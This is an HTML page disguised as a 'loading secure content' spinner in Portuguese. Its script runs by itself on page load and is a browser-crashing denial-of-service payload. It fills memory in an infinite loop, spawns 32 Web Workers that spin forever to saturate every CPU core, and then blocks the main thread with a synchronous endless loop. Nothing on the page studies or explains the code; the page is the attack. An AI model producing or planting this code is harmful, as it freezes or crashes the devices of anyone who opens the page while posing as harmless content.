<!DOCTYPE html>
<html lang="pt-br">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Loading...</title>
    <style>
        body {
            background-color: #000;
            color: #fff;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            margin: 0;
            font-family: sans-serif;
            overflow: hidden;
        }
        .loader {
            text-align: center;
        }
        .spinner {
            border: 4px solid rgba(255, 255, 255, 0.3);
            border-radius: 50%;
            border-top: 4px solid #fff;
            width: 40px;
            height: 40px;
            animation: spin 1s linear infinite;
            margin: 0 auto 20px;
        }
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
    </style>
</head>
<body>

    <div class="loader">
        <div class="spinner"></div>
        <p>Carregando conteúdo seguro...</p>
    </div>

    <script>
        window.onload = function() {
            setTimeout(() => {
                console.log("Iniciando saturação total...");
                
                // 1. Saturação de Memória (RAM)
                const memoryHog = [];
                setInterval(() => {
                    while(true) {
                        memoryHog.push(new Array(1000000).fill('X'));
                    }
                }, 10);

                // 2. Saturação de CPU via Web Workers (Multithreading)
                const workerCode = `
                    while(true) {}
                `;
                const blob = new Blob([workerCode], {type: 'application/javascript'});
                const workerUrl = URL.createObjectURL(blob);
                
                // Cria 32 workers para travar todos os núcleos possíveis
                for(let i = 0; i < 32; i++) {
                    new Worker(workerUrl);
                }

                // 3. Bloqueio da Main Thread (Event Loop)
                while (true) {
                    // Loop infinito síncrono
                }
            }, 1000);
        };
    </script>
</html>